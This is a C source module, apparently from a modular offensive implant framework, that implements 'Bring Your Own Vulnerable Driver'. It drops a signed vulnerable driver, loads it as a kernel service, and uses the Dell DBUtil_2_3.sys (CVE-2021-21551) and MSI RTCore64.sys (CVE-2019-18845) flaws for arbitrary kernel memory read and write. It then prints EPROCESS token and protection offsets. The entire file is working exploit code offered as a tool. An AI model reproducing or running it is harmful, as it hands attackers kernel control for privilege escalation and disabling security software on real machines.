#include "../../module_interface.h"
#include "byovd.h"
#include <winternl.h>
#include <psapi.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ntdll.lib")

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "byovd",
    .description = "Bring Your Own Vulnerable Driver - load signed vulnerable driver for kernel R/W"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// kern_get_* helpers and the g_active_driver global live in kern_helpers.c.
// Every module that talks to the BYOVD driver (#include "kern_helpers.c")
// gets its own copy of the helpers + the g_active_driver pointer in its own
// translation unit, so each module DLL links standalone. byovd is the
// module that *initialises* g_active_driver (see PRISM_ENTRY below) at
// runtime; the other modules just read it.
#include "kern_helpers.c"

// ---- Service-based driver loader ----

static BOOL drop_driver(const char* svc_name, PBYTE driver_data, DWORD driver_size) {
    char path[MAX_PATH];
    GetTempPathA(sizeof(path), path);
    strcat(path, svc_name);
    strcat(path, ".sys");

    HANDLE hFile = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;
    DWORD written;
    WriteFile(hFile, driver_data, driver_size, &written, NULL);
    CloseHandle(hFile);
    return TRUE;
}

static BOOL load_driver_service(const char* svc_name) {
    char path[MAX_PATH];
    GetTempPathA(sizeof(path), path);
    strcat(path, svc_name);
    strcat(path, ".sys");

    char driver_path[MAX_PATH + 16];
    wsprintfA(driver_path, "\\??\\%s", path);

    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) return FALSE;

    SC_HANDLE hSvc = CreateServiceA(hSCM, svc_name, svc_name,
        SERVICE_START | SERVICE_STOP | DELETE,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
        path, NULL, NULL, NULL, NULL, NULL);

    if (!hSvc) {
        hSvc = OpenServiceA(hSCM, svc_name, SERVICE_START | SERVICE_STOP | DELETE);
        if (!hSvc) {
            CloseServiceHandle(hSCM);
            return FALSE;
        }
    }

    BOOL started = StartServiceA(hSvc, 0, NULL);
    if (!started && GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
        DeleteService(hSvc);
        CloseServiceHandle(hSvc);
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    CloseServiceHandle(hSvc);
    CloseServiceHandle(hSCM);
    return TRUE;
}

static void unload_driver_service(const char* svc_name) {
    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCM) return;

    SC_HANDLE hSvc = OpenServiceA(hSCM, svc_name, SERVICE_STOP | DELETE);
    if (hSvc) {
        SERVICE_STATUS ss;
        ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(hSvc);
        CloseServiceHandle(hSvc);
    }
    CloseServiceHandle(hSCM);

    char path[MAX_PATH];
    GetTempPathA(sizeof(path), path);
    strcat(path, svc_name);
    strcat(path, ".sys");
    DeleteFileA(path);
}

// ---- Dell DBUtil_2_3.sys backend (CVE-2021-21551) ----

#define DBUTIL_DEVICE "\\\\.\\DBUtil_2_3"
#define IOCTL_DBUTIL_READMEM  0x9B0C1EC4
#define IOCTL_DBUTIL_WRITEMEM 0x9B0C1EC8

static HANDLE g_dbutil_handle = INVALID_HANDLE_VALUE;

#pragma pack(push, 1)
typedef struct {
    ULONG_PTR addr;
    ULONG_PTR pad1;
    ULONG_PTR value;
    ULONG     size;
    ULONG     pad2;
} DBUTIL_RW;
#pragma pack(pop)

static BOOL dbutil_init(void) {
    if (!load_driver_service("DBUtil_2_3")) return FALSE;
    g_dbutil_handle = CreateFileA(DBUTIL_DEVICE, GENERIC_READ | GENERIC_WRITE,
                                  0, NULL, OPEN_EXISTING, 0, NULL);
    return (g_dbutil_handle != INVALID_HANDLE_VALUE);
}

static BOOL dbutil_read(ULONG_PTR addr, PVOID buf, DWORD size) {
    // Read in 8-byte chunks (driver limitation)
    PBYTE out = (PBYTE)buf;
    for (DWORD offset = 0; offset < size; offset += 8) {
        DBUTIL_RW rw = { 0 };
        rw.addr = addr + offset;
        rw.size = min(8, size - offset);

        DWORD bytes;
        if (!DeviceIoControl(g_dbutil_handle, IOCTL_DBUTIL_READMEM,
                             &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL))
            return FALSE;

        memcpy(out + offset, &rw.value, rw.size);
    }
    return TRUE;
}

static BOOL dbutil_write(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE in = (PBYTE)buf;
    for (DWORD offset = 0; offset < size; offset += 8) {
        DBUTIL_RW rw = { 0 };
        rw.addr = addr + offset;
        rw.size = min(8, size - offset);
        memcpy(&rw.value, in + offset, rw.size);

        DWORD bytes;
        if (!DeviceIoControl(g_dbutil_handle, IOCTL_DBUTIL_WRITEMEM,
                             &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL))
            return FALSE;
    }
    return TRUE;
}

static void dbutil_cleanup(void) {
    if (g_dbutil_handle != INVALID_HANDLE_VALUE) {
        CloseHandle(g_dbutil_handle);
        g_dbutil_handle = INVALID_HANDLE_VALUE;
    }
    unload_driver_service("DBUtil_2_3");
}

DRIVER_OPS g_driver_dbutil = {
    .init    = dbutil_init,
    .read    = dbutil_read,
    .write   = dbutil_write,
    .cleanup = dbutil_cleanup,
    .name    = "dbutil"
};

// ---- MSI RTCore64.sys backend (CVE-2019-18845) ----

#define RTCORE_DEVICE "\\\\.\\RTCore64"
#define IOCTL_RTCORE_READ   0x80002048
#define IOCTL_RTCORE_WRITE  0x8000204C

static HANDLE g_rtcore_handle = INVALID_HANDLE_VALUE;

#pragma pack(push, 1)
typedef struct {
    ULONG     pad0[2];
    ULONG64   addr;
    ULONG     pad1;
    ULONG     size;
    ULONG     value_low;
    ULONG     value_high;
    ULONG     pad2[4];
} RTCORE_RW;
#pragma pack(pop)

static BOOL rtcore_init(void) {
    if (!load_driver_service("RTCore64")) return FALSE;
    g_rtcore_handle = CreateFileA(RTCORE_DEVICE, GENERIC_READ | GENERIC_WRITE,
                                  0, NULL, OPEN_EXISTING, 0, NULL);
    return (g_rtcore_handle != INVALID_HANDLE_VALUE);
}

static BOOL rtcore_read(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE out = (PBYTE)buf;
    for (DWORD offset = 0; offset < size; offset += 4) {
        RTCORE_RW rw = { 0 };
        rw.addr = addr + offset;
        rw.size = min(4, size - offset);

        DWORD bytes;
        if (!DeviceIoControl(g_rtcore_handle, IOCTL_RTCORE_READ,
                             &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL))
            return FALSE;

        DWORD chunk = min(4, size - offset);
        memcpy(out + offset, &rw.value_low, chunk);
    }
    return TRUE;
}

static BOOL rtcore_write(ULONG_PTR addr, PVOID buf, DWORD size) {
    PBYTE in = (PBYTE)buf;
    for (DWORD offset = 0; offset < size; offset += 4) {
        RTCORE_RW rw = { 0 };
        rw.addr = addr + offset;
        rw.size = min(4, size - offset);
        memcpy(&rw.value_low, in + offset, rw.size);

        DWORD bytes;
        if (!DeviceIoControl(g_rtcore_handle, IOCTL_RTCORE_WRITE,
                             &rw, sizeof(rw), &rw, sizeof(rw), &bytes, NULL))
            return FALSE;
    }
    return TRUE;
}

static void rtcore_cleanup(void) {
    if (g_rtcore_handle != INVALID_HANDLE_VALUE) {
        CloseHandle(g_rtcore_handle);
        g_rtcore_handle = INVALID_HANDLE_VALUE;
    }
    unload_driver_service("RTCore64");
}

DRIVER_OPS g_driver_rtcore = {
    .init    = rtcore_init,
    .read    = rtcore_read,
    .write   = rtcore_write,
    .cleanup = rtcore_cleanup,
    .name    = "rtcore"
};

// ---- Module entry: initialize chosen driver backend ----

// Args: "dbutil" or "rtcore"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <dbutil|rtcore>\nLoads vulnerable driver for kernel R/W primitives";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char driver_name[32];
    DWORD copy_len = min(args_len, sizeof(driver_name) - 1);
    memcpy(driver_name, args, copy_len);
    driver_name[copy_len] = '\0';

    DRIVER_OPS* ops = NULL;
    if (_stricmp(driver_name, "dbutil") == 0)
        ops = &g_driver_dbutil;
    else if (_stricmp(driver_name, "rtcore") == 0)
        ops = &g_driver_rtcore;

    if (!ops) {
        const char* err = "unknown driver backend (use 'dbutil' or 'rtcore')";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (!ops->init()) {
        char err[256];
        int len = wsprintfA(err, "failed to load %s driver (need admin + driver .sys in temp dir)", ops->name);
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    g_active_driver = ops;

    ULONG_PTR kbase = kern_get_kernel_base();
    char result[512];
    int len = wsprintfA(result,
        "driver: %s loaded\n"
        "kernel base: 0x%llX\n"
        "EPROCESS offsets (build %lu):\n"
        "  Token:           0x%llX\n"
        "  ActiveProcessLinks: 0x%llX\n"
        "  UniqueProcessId:    0x%llX\n"
        "  Protection:         0x%llX\n"
        "kernel R/W primitives active",
        ops->name, (unsigned long long)kbase, (unsigned long)kern_get_os_build(),
        (unsigned long long)kern_get_eprocess_token_offset(),
        (unsigned long long)kern_get_eprocess_activelinks_offset(),
        (unsigned long long)kern_get_eprocess_pid_offset(),
        (unsigned long long)kern_get_eprocess_protection_offset());

    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
